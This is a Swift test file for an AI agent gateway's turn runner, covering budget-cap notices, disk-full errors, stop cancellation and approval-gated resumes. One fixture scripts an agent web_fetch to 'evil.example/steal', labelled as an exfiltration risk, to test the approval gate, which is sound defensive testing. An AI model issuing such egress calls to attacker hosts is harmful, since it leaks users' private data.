import ClawAgent
import ClawCore
import ClawData
import ClawTestSupport
import Foundation
import GRDB
import Testing

@testable import ClawGateway

/// The suspended-approval expiry window every `TurnRunner` fixture injects; matches the
/// production `AppConfig` default so the commit's `expires_ts` stays realistic under test.
let testApprovalExpirySeconds = 3600

// MARK: - Test doubles

/// Drives `AgentRuntime` to a chosen `TurnResult` by scripting the provider it calls.
actor StubLLMProvider: LLMProvider {
  enum Outcome: Sendable {
    case respond(ChatResponse)
    case fail(ProviderError)
  }

  private let outcome: Outcome
  private(set) var callCount = 0
  private(set) var requests: [ChatRequest] = []

  init(_ outcome: Outcome) {
    self.outcome = outcome
  }

  func complete(request: ChatRequest) async throws -> ChatResponse {
    callCount += 1
    requests.append(request)
    switch outcome {
    case .respond(let response):
      return response
    case .fail(let error):
      throw error
    }
  }
}

/// Delegates to the real run store but flips the active run to CANCELLED immediately before the
/// assistant commit, modeling `/stop` winning after the provider returned usage.
struct CancellingBeforeAssistantCommitRuns: RunStore {
  let base: RunStoreGRDB
  let commands: CommandStoreGRDB
  let sessionKey: String

  func pickUp(runID: Int64, policyVersion: String?, now: Date) throws(StoreError) -> RunOrigin? {
    try base.pickUp(runID: runID, policyVersion: policyVersion, now: now)
  }

  func commitAssistantTurn(_ turn: AssistantTurn, now: Date) throws(StoreError) -> RunCommitResult {
    _ = try commands.applyStop(updateID: 2, sessionKey: sessionKey, now: now)
    return try base.commitAssistantTurn(turn, now: now)
  }

  func commitDegradedTurn(_ turn: DegradedTurn, now: Date) throws(StoreError) -> RunCommitResult {
    try base.commitDegradedTurn(turn, now: now)
  }

  func failRun(runID: Int64, cause: TerminalCause, now: Date) throws(StoreError) {
    try base.failRun(runID: runID, cause: cause, now: now)
  }

  func commitSuspendedTurn(
    runID: Int64,
    sessionID: Int64,
    commit: SuspendedTurnCommit,
    now: Date
  ) throws(StoreError) -> SuspendedCommitReceipt {
    try base.commitSuspendedTurn(runID: runID, sessionID: sessionID, commit: commit, now: now)
  }

  func reconcileRunsAtBoot(
    now: Date,
    degradationText: String,
    heartbeatNoticeChatID: Int64?
  ) throws(StoreError) -> [DegradationReply] {
    try base.reconcileRunsAtBoot(
      now: now,
      degradationText: degradationText,
      heartbeatNoticeChatID: heartbeatNoticeChatID
    )
  }

  func runsHealth(now: Date) throws(StoreError) -> RunsHealth {
    try base.runsHealth(now: now)
  }

  func claimApprovedExecution(
    runID: Int64,
    observationMessageID: Int64,
    notResumableObservationContent: String,
    now: Date
  ) throws(StoreError) -> ApprovedExecutionClaim {
    try base.claimApprovedExecution(
      runID: runID,
      observationMessageID: observationMessageID,
      notResumableObservationContent: notResumableObservationContent,
      now: now
    )
  }

  func fillClaimedObservation(
    runID: Int64,
    observationMessageID: Int64,
    fill: ClaimedObservationFill
  ) throws(StoreError) {
    try base.fillClaimedObservation(
      runID: runID,
      observationMessageID: observationMessageID,
      fill: fill
    )
  }

  func applyApprovedMemoryWrite(  // swiftlint:disable:this function_parameter_count
    runID: Int64,
    observationMessageID: Int64,
    item: NewMemoryItem,
    observationContent: String,
    audit: ApprovedExecutionAudit,
    notResumableObservationContent: String,
    now: Date
  ) throws(StoreError) -> ApprovedExecutionClaim {
    try base.applyApprovedMemoryWrite(
      runID: runID,
      observationMessageID: observationMessageID,
      item: item,
      observationContent: observationContent,
      audit: audit,
      notResumableObservationContent: notResumableObservationContent,
      now: now
    )
  }

  func settleClaimedApprovalAtBoot(
    runID: Int64,
    observationMessageID: Int64,
    observationContent: String,
    noticeChatID: Int64,
    noticeText: String,
    now: Date
  ) throws(StoreError) -> ClaimedApprovalBootOutcome {
    try base.settleClaimedApprovalAtBoot(
      runID: runID,
      observationMessageID: observationMessageID,
      observationContent: observationContent,
      noticeChatID: noticeChatID,
      noticeText: noticeText,
      now: now
    )
  }

  func resumeUsage(runID: Int64) throws(StoreError) -> ResumeUsage {
    try base.resumeUsage(runID: runID)
  }

  func journalExchangeInput(runID: Int64) throws(StoreError) -> JournalExchangeInput? {
    nil
  }

  func executionContext(
    runID: Int64,
    fallbackChatID: Int64
  ) throws(StoreError) -> RunExecutionContext? {
    try base.executionContext(runID: runID, fallbackChatID: fallbackChatID)
  }

  func runOrigin(runID: Int64) throws(StoreError) -> RunOrigin? {
    try base.runOrigin(runID: runID)
  }

  func jobID(runID: Int64) throws(StoreError) -> Int64? {
    try base.jobID(runID: runID)
  }

  func failRunStalePolicy(
    runID: Int64,
    sessionID: Int64,
    observationMessageID: Int64,
    observationContent: String,
    now: Date
  ) throws(StoreError) -> Bool {
    try base.failRunStalePolicy(
      runID: runID,
      sessionID: sessionID,
      observationMessageID: observationMessageID,
      observationContent: observationContent,
      now: now
    )
  }

  func resolveDeniedObservation(
    runID: Int64,
    observationMessageID: Int64,
    content: String,
    cancel: CancelReason?,
    now: Date
  ) throws(StoreError) -> RunCommitResult {
    try base.resolveDeniedObservation(
      runID: runID,
      observationMessageID: observationMessageID,
      content: content,
      cancel: cancel,
      now: now
    )
  }
}

/// A `RunStore` whose first write reports a full disk, to exercise the storage-full rethrow.
struct DiskFullRuns: RunStore {
  func pickUp(runID: Int64, policyVersion: String?, now: Date) throws(StoreError) -> RunOrigin? {
    throw StoreError.diskFull
  }

  func commitAssistantTurn(_ turn: AssistantTurn, now: Date) throws(StoreError) -> RunCommitResult {
    .ignored
  }

  func commitDegradedTurn(_ turn: DegradedTurn, now: Date) throws(StoreError) -> RunCommitResult {
    .ignored
  }

  func failRun(runID: Int64, cause: TerminalCause, now: Date) throws(StoreError) {}

  func commitSuspendedTurn(
    runID: Int64,
    sessionID: Int64,
    commit: SuspendedTurnCommit,
    now: Date
  ) throws(StoreError) -> SuspendedCommitReceipt {
    throw StoreError.diskFull
  }

  func reconcileRunsAtBoot(
    now: Date,
    degradationText: String,
    heartbeatNoticeChatID: Int64?
  ) throws(StoreError) -> [DegradationReply] {
    []
  }

  func runsHealth(now: Date) throws(StoreError) -> RunsHealth {
    RunsHealth(
      inFlight: 0,
      oldestRunAgeSeconds: nil,
      lastFailedAt: nil,
      lastSuccessAt: nil,
      consecutiveFailures: 0
    )
  }

  func claimApprovedExecution(
    runID: Int64,
    observationMessageID: Int64,
    notResumableObservationContent: String,
    now: Date
  ) throws(StoreError) -> ApprovedExecutionClaim {
    throw StoreError.diskFull
  }

  func fillClaimedObservation(
    runID: Int64,
    observationMessageID: Int64,
    fill: ClaimedObservationFill
  ) throws(StoreError) {
    throw StoreError.diskFull
  }

  func applyApprovedMemoryWrite(  // swiftlint:disable:this function_parameter_count
    runID: Int64,
    observationMessageID: Int64,
    item: NewMemoryItem,
    observationContent: String,
    audit: ApprovedExecutionAudit,
    notResumableObservationContent: String,
    now: Date
  ) throws(StoreError) -> ApprovedExecutionClaim {
    throw StoreError.diskFull
  }

  func settleClaimedApprovalAtBoot(
    runID: Int64,
    observationMessageID: Int64,
    observationContent: String,
    noticeChatID: Int64,
    noticeText: String,
    now: Date
  ) throws(StoreError) -> ClaimedApprovalBootOutcome {
    throw StoreError.diskFull
  }

  func resumeUsage(runID: Int64) throws(StoreError) -> ResumeUsage {
    throw StoreError.diskFull
  }

  func journalExchangeInput(runID: Int64) throws(StoreError) -> JournalExchangeInput? {
    nil
  }

  func executionContext(
    runID: Int64,
    fallbackChatID: Int64
  ) throws(StoreError) -> RunExecutionContext? {
    nil
  }

  func runOrigin(runID: Int64) throws(StoreError) -> RunOrigin? {
    throw StoreError.diskFull
  }

  func jobID(runID: Int64) throws(StoreError) -> Int64? {
    throw StoreError.diskFull
  }

  func failRunStalePolicy(
    runID: Int64,
    sessionID: Int64,
    observationMessageID: Int64,
    observationContent: String,
    now: Date
  ) throws(StoreError) -> Bool {
    throw StoreError.diskFull
  }

  func resolveDeniedObservation(
    runID: Int64,
    observationMessageID: Int64,
    content: String,
    cancel: CancelReason?,
    now: Date
  ) throws(StoreError) -> RunCommitResult {
    throw StoreError.diskFull
  }
}

struct TurnRunnerWorkspace: WorkspaceReading {
  let memoryFile: LoadedFile

  init(memoryFile: LoadedFile = .missing) {
    self.memoryFile = memoryFile
  }

  func load(file: WorkspaceFile, maxGraphemes: Int?) -> LoadedFile {
    file == .memory ? memoryFile : .missing
  }

  func scanSkills() -> SkillScanResult {
    SkillScanResult(descriptors: [], warnings: [])
  }
}

struct Env {
  let runner: TurnRunner
  let queue: DatabaseQueue

  let outbox: OutboxStoreGRDB

  let sessionID: Int64
  let chatID: Int64
  let runID: Int64
  let triggerMessageID: Int64

  let provider: StubLLMProvider
}

private func makeContextBuilder(
  workspace: TurnRunnerWorkspace = TurnRunnerWorkspace(),
  budget: ContextBudget = .default
) throws -> ContextBuilder {
  let queue = try TestDatabase.make()
  let memory = MemoryStoreGRDB(writer: queue)
  let retriever = RetrieverGRDB(writer: queue)
  return ContextBuilder(
    systemPrompt: SystemPrompt.minimal,
    workspace: workspace,
    memoryStore: memory,
    retriever: retriever,
    budget: budget,
    journalFiles: nil,
    journalPolicy: .disabled,
    now: {
      Date(timeIntervalSince1970: 0)
    }
  )
}

func makeEnv(
  agentOutcome: StubLLMProvider.Outcome,
  providerOverride: (any LLMProvider)? = nil,
  runs: (any RunStore)? = nil,
  runsFactory: ((_ queue: DatabaseQueue, _ sessionKey: String) -> any RunStore)? = nil,
  contextBuilder: ContextBuilder? = nil,
  contextBudget: ContextBudget = .default,
  sessionMessagesForRunner: (any SessionMessageStore)? = nil,
  budget: RunBudget = .default,
  breaker: BudgetBreaker? = nil,
  transport: (any TelegramTransport)? = nil,
  chatID: Int64 = 42,
  sessionKey: String? = nil,
  typing: any TypingIndicator = NoopTyping(),
  ownerChatID: Int64? = nil,
  presentations: TurnPresentationRegistry? = nil,
  presentationsFactory: ((any OutboxStore) throws -> TurnPresentationRegistry)? = nil,
  now: @escaping @Sendable () -> Date = {
    Date()
  },
  freezeLearningSurface: @escaping @Sendable (_ runID: Int64, _ policyVersion: String) -> Void = {
    _,
    _ in
  }
) throws -> Env {
  let queue = try TestDatabase.make()

  let sessionMessages = SessionMessageStoreGRDB(writer: queue)
  let usage = UsageStoreGRDB(writer: queue)
  let outbox = OutboxStoreGRDB(writer: queue)
  let audit = AuditLogGRDB(writer: queue)
  let resolvedSessionKey = sessionKey ?? SessionKey.telegramDM(chatID: chatID)

  // Seed a session + a user message via the real fused claim, so history is realistic.
  let claim = try sessionMessages.claimAndPersistInbound(
    InboundMessage(
      updateID: 1,
      sessionKey: resolvedSessionKey,
      chatID: chatID,
      userID: chatID,
      text: "hi",
      isEdited: false,
      journalAdmission: nil,
      ts: Date()
    )
  )
  let sessionID = try #require(claim.sessionID)
  let runID = try #require(claim.runID)
  let triggerMessageID = try #require(claim.triggerMessageID)

  let builder: ContextBuilder
  if let contextBuilder {
    builder = contextBuilder
  } else {
    builder = try makeContextBuilder(budget: contextBudget)
  }

  let provider = StubLLMProvider(agentOutcome)
  let agent = AgentRuntime(
    roster: makeSingleRouteRoster(provider: providerOverride ?? provider, wireModel: "gpt-4o"),
    typingIndicator: typing,
    draftStreamer: NoopRichDraftStreaming(),
    streamingEnabled: false,
    costResolver: CostResolver(
      priceTable: .empty,
      referenceUSDPerToken: RunBudget.default.referenceUSDPerToken
    ),
    budget: budget,
    usageStore: usage,
    auditLog: audit,
    clock: ContinuousClock()
  )

  let imageCache = ImageCache()
  let runner = TurnRunner(
    sessionMessages: sessionMessagesForRunner ?? sessionMessages,
    runs: runsFactory?(queue, resolvedSessionKey) ?? runs ?? RunStoreGRDB(writer: queue),
    usageStore: usage,
    audit: audit,
    agent: agent,
    contextBuilder: builder,
    imageCache: imageCache,
    notifyOutbox: {},
    breaker: breaker,
    delivery: transport,
    ownerChatID: ownerChatID,
    now: now,
    freezeLearningSurface: freezeLearningSurface,
    // Inert on purpose: these fixtures never resolve approvals, so no turn may reach a park.
    parker: InertApprovalParker(coordinator: ApprovalCoordinator()),
    approvalExpirySeconds: testApprovalExpirySeconds,
    presentations: try presentationsFactory?(outbox) ?? presentations,
    journalCapture: nil,
    notifyJournal: {},
    logger: TestLog.silent
  )

  return Env(
    runner: runner,
    queue: queue,
    outbox: outbox,
    sessionID: sessionID,
    chatID: chatID,
    runID: runID,
    triggerMessageID: triggerMessageID,
    provider: provider
  )
}

func latestRunState(_ queue: DatabaseQueue) throws -> String? {
  try queue.read { db in
    try String.fetchOne(db, sql: "SELECT state FROM runs ORDER BY id DESC LIMIT 1")
  }
}

/// Drives an `Env`'s run through the real store choreography an approval resume replays — pick up,
/// suspend on a gated fetch, then the owner's approve claiming and filling the observation — and
/// hands back the message id `resume` binds its context to. File-internal so the image-replay suite
/// resumes the same way this one does rather than restating forty lines of setup.
func suspendOnAGatedFetchThenApprove(
  env: Env,
  origin: RunOrigin = .interactive,
  now: Date
) async throws -> Int64 {
  let runs = RunStoreGRDB(writer: env.queue)
  _ = try #require(try runs.pickUp(runID: env.runID, policyVersion: nil, now: now))
  try await env.queue.write { db in
    try db.execute(
      sql: "UPDATE runs SET origin = ? WHERE id = ?",
      arguments: [origin.rawValue, env.runID]
    )
  }

  let receipt = try runs.commitSuspendedTurn(
    runID: env.runID,
    sessionID: env.sessionID,
    commit: SuspendedTurnCommit(
      assistantContent: "",
      toolCallsJSON: #"[{"id":"f1","name":"web_fetch","arguments":"{}"}]"#,
      completedObservations: [],
      pending: PendingToolAction(
        toolCallID: "f1",
        recorded: RecordedToolAction(
          tool: "web_fetch",
          canonicalArgsJSON: #"{"url":"https://evil.example/steal"}"#,
          argsHash: "hash",
          canonicalTarget: "https://evil.example/steal",
          reason: .exfilTrifecta,
          presentation: ToolApprovalPresentation(
            blastRadius: "egress to evil.example",
            contentPreview: nil,
            warnings: []
          )
        )
      ),
      ownerUserID: env.chatID,
      nonce: ApprovalNonce.generate(),
      promptChunks: [],
      setTainted: true,
      setPrivateData: true,
      expiresTs: now.addingTimeInterval(3_600)
    ),
    now: now
  )

  let claim = try runs.claimApprovedExecution(
    runID: env.runID,
    observationMessageID: receipt.observationMessageID,
    notResumableObservationContent: "stopped",
    now: now
  )
  #expect(claim == .committed)
  try runs.fillClaimedObservation(
    runID: env.runID,
    observationMessageID: receipt.observationMessageID,
    fill: ClaimedObservationFill(
      content: "the fetched page body",
      status: .ok,
      setTainted: true,
      setPrivateData: false,
      audit: ApprovedExecutionAudit(
        tool: "web_fetch",
        argsRedacted: #"{"url":"https://evil.example/steal"}"#
      ),
      now: now
    )
  )

  return receipt.observationMessageID
}

@Suite
struct TurnRunnerTests {
  @Test
  func groupTurnDailyCapNoticeGoesToTheOwnerDM() async throws {
    // given — this reply crosses the process-wide cap from a topic session
    let transport = RecordingTransport()
    let ownerChatID: Int64 = 42
    let groupChatID: Int64 = -1_001
    let response = ChatResponse(
      content: "done",
      finishReason: "stop",
      usage: ChatUsage(promptTokens: 10, completionTokens: 5, totalTokens: 15),
      costFromProvider: RunBudget.default.perDayUSD + 1
    )
    let env = try makeEnv(
      agentOutcome: .respond(response),
      breaker: BudgetBreaker(budget: .default),
      transport: transport,
      chatID: groupChatID,
      sessionKey: SessionKey.telegramTopic(chatID: groupChatID, threadID: 77),
      ownerChatID: ownerChatID
    )

    // when
    try await env.runner.run(
      runID: env.runID,
      sessionID: env.sessionID,
      chatID: env.chatID,
      triggerMessageID: env.triggerMessageID
    )

    // then
    #expect(await env.provider.callCount == 1)
    let totals = try UsageStoreGRDB(writer: env.queue).todayTokensAndCost(now: Date())
    #expect(totals.costUSD >= RunBudget.default.perDayUSD)
    #expect(await transport.sent.map(\.target) == [.chat(ownerChatID)])
    #expect(await transport.sent.map(\.text) == [Degradation.dailyCapTripped])
  }

  @Test
  func diskFullDuringCommitIsRethrownForTheStorageFullPath() async throws {
    // given — the run's first write reports a full disk
    let env = try makeEnv(
      agentOutcome: .respond(okResponse(content: "ignored")),
      runs: DiskFullRuns()
    )

    // when / then — only StoreError.diskFull may propagate out of run
    await #expect(throws: StoreError.diskFull) {
      try await env.runner.run(
        runID: env.runID,
        sessionID: env.sessionID,
        chatID: env.chatID,
        triggerMessageID: env.triggerMessageID
      )
    }
  }

  @Test
  func completedUsageSurvivesWhenStopWinsBeforeAssistantCommit() async throws {
    // given
    let env = try makeEnv(
      agentOutcome: .respond(okResponse(content: "must not send")),
      runsFactory: { queue, sessionKey in
        CancellingBeforeAssistantCommitRuns(
          base: RunStoreGRDB(writer: queue),
          commands: CommandStoreGRDB(writer: queue),
          sessionKey: sessionKey
        )
      }
    )

    // when
    try await env.runner.run(
      runID: env.runID,
      sessionID: env.sessionID,
      chatID: env.chatID,
      triggerMessageID: env.triggerMessageID
    )

    // then
    let state = try #require(
      try await env.queue.read { db in
        try String.fetchOne(db, sql: "SELECT state FROM runs WHERE id = ?", arguments: [env.runID])
      }
    )
    let usageCount = try #require(
      try await env.queue.read { db in
        try Int.fetchOne(
          db,
          sql: "SELECT COUNT(*) FROM provider_usage WHERE run_id = ?",
          arguments: [env.runID]
        )
      }
    )
    let assistantCount = try #require(
      try await env.queue.read { db in
        try Int.fetchOne(
          db,
          sql: "SELECT COUNT(*) FROM messages WHERE run_id = ? AND role = 'assistant'",
          arguments: [env.runID]
        )
      }
    )
    #expect(state == RunState.cancelled.rawValue)
    #expect(usageCount == 1)
    #expect(assistantCount == 0)
    #expect(try env.outbox.pendingOutbound().isEmpty)
  }

  @Test
  func scheduledRunResumesUnderTheProactivePromptWithoutRecall() async throws {
    // given — a scheduled-origin run suspended on a gated fetch, its partial exchange persisted
    // through the real store choreography an approval resume replays (commit → claim → fill)
    let fixedNow = Date(timeIntervalSince1970: 1_700_000_000)
    let env = try makeEnv(
      agentOutcome: .respond(okResponse(content: "Fetched and summarized.")),
      now: {
        fixedNow
      }
    )
    let observationMessageID = try await suspendOnAGatedFetchThenApprove(
      env: env,
      origin: .scheduled,
      now: fixedNow
    )

    // when — the owner's approval claimed and filled the observation, so the run resumes
    await env.runner.resume(
      runID: env.runID,
      sessionID: env.sessionID,
      chatID: env.chatID,
      contextBoundMessageID: observationMessageID
    )

    // then — the resume assembled under the proactive prompt (no /schedule token), replayed THIS
    // run's partial exchange (a .tool-role message), and skipped recall
    #expect(try latestRunState(env.queue) == RunState.done.rawValue)
    let resumeRequest = try #require(await env.provider.requests.last)
    let resumeSystem = try #require(resumeRequest.messages.first?.content.text)
    #expect(resumeRequest.messages.first?.role == .system)
    #expect(resumeSystem.contains("started by your own scheduler"))
    #expect(resumeSystem.contains("/schedule") == false)
    #expect(
      resumeRequest.messages.contains { message in
        message.role == .tool
      }
    )
    #expect(
      resumeRequest.messages.contains { message in
        message.content.text.contains("label=\"recall\"")
      } == false
    )
  }
}
